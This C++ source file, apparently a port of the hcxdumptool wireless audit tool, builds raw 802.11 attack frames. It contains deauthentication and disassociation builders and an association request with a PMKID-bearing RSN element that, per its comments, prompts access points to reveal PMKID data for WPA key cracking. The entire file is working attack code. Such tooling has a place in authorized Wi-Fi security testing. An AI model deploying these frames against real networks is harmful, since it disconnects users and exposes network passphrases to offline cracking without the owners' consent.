/*===========================================================================*/
/* attack.cpp — 802.11 attack frame builders (port of hcxdumptool).          */
/*===========================================================================*/
#include "attack.h"
#include <string.h>

namespace hcxpcap {

/* Dur/ID usado por hcxdumptool para tramas de gestión de ataque. */
#define ATTACK_DURATION 0x013a

static size_t buildMgmtHdr(uint8_t *dst, uint8_t subtype,
                           const uint8_t *addr1, const uint8_t *addr2,
                           const uint8_t *addr3)
{
    dst[0] = (uint8_t)((subtype << 4) & 0xf0);  /* type=mgmt(0) + subtype */
    dst[1] = 0x00;
    dst[2] = (uint8_t)(ATTACK_DURATION & 0xff);
    dst[3] = (uint8_t)(ATTACK_DURATION >> 8);
    memcpy(dst + 4,  addr1, 6);
    memcpy(dst + 10, addr2, 6);
    memcpy(dst + 16, addr3, 6);
    dst[22] = 0x00;  /* sequence (en_sys_seq=false) */
    dst[23] = 0x00;
    return 24;
}

size_t buildDeauth(uint8_t *dst, const uint8_t *client, const uint8_t *ap,
                   uint16_t reason)
{
    size_t i = buildMgmtHdr(dst, 0x0c, client, ap, ap);  /* subtype deauth */
    dst[i++] = (uint8_t)(reason & 0xff);
    dst[i++] = (uint8_t)(reason >> 8);
    return i;
}

size_t buildDisassoc(uint8_t *dst, const uint8_t *client, const uint8_t *ap,
                     uint16_t reason)
{
    size_t i = buildMgmtHdr(dst, 0x0a, client, ap, ap);  /* subtype disassoc */
    dst[i++] = (uint8_t)(reason & 0xff);
    dst[i++] = (uint8_t)(reason >> 8);
    return i;
}

size_t buildAuthReq(uint8_t *dst, const uint8_t *ap, const uint8_t *client)
{
    size_t i = buildMgmtHdr(dst, 0x0b, ap, client, ap);  /* subtype auth */
    dst[i++] = 0x00; dst[i++] = 0x00;   /* algorithm: open system */
    dst[i++] = 0x01; dst[i++] = 0x00;   /* sequence: 1 */
    dst[i++] = 0x00; dst[i++] = 0x00;   /* status: success */
    return i;
}

/* Cuerpo del association request (hcxdumptool associationrequestdata):
 * supported rates + extended rates + RSN IE (CCMP/CCMP/PSK + PMKID) + RM + op.
 * El PMKID en el RSN IE dispara la respuesta AP-less (M1 con PMKID del AP). */
static const uint8_t assoc_body[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x8c, 0x12, 0x98, 0x24,
    0x32, 0x04, 0xb0, 0x48, 0x60, 0x6c,
    0x30, 0x26, 0x01, 0x00,             /* RSN IE: tag, len=38, version */
    0x00, 0x0f, 0xac, 0x04,             /* group cipher CCMP */
    0x01, 0x00,
    0x00, 0x0f, 0xac, 0x04,             /* pairwise CCMP */
    0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02,             /* AKM PSK */
    0x80, 0x00,                         /* RSN capabilities */
    0x01, 0x00,                         /* PMKID count 1 */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,   /* PMKID (16 bytes) */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x46, 0x05, 0x7b, 0x00, 0x02, 0x00, 0x00,
    0x3b, 0x04, 0x51, 0x51, 0x53, 0x54
};

size_t buildAssocReq(uint8_t *dst, const uint8_t *ap, const uint8_t *client,
                     const uint8_t *essid, uint8_t essid_len)
{
    size_t i = buildMgmtHdr(dst, 0x00, ap, client, ap);  /* subtype assoc req */
    dst[i++] = 0x31; dst[i++] = 0x04;   /* capability */
    dst[i++] = 0x05; dst[i++] = 0x00;   /* listen interval */
    dst[i++] = 0x00; dst[i++] = essid_len;  /* SSID IE */
    if (essid_len != 0 && essid != nullptr) {
        memcpy(dst + i, essid, essid_len);
        i += essid_len;
    }
    memcpy(dst + i, assoc_body, sizeof(assoc_body));
    i += sizeof(assoc_body);
    return i;
}

} /* namespace hcxpcap */
/*===========================================================================*/
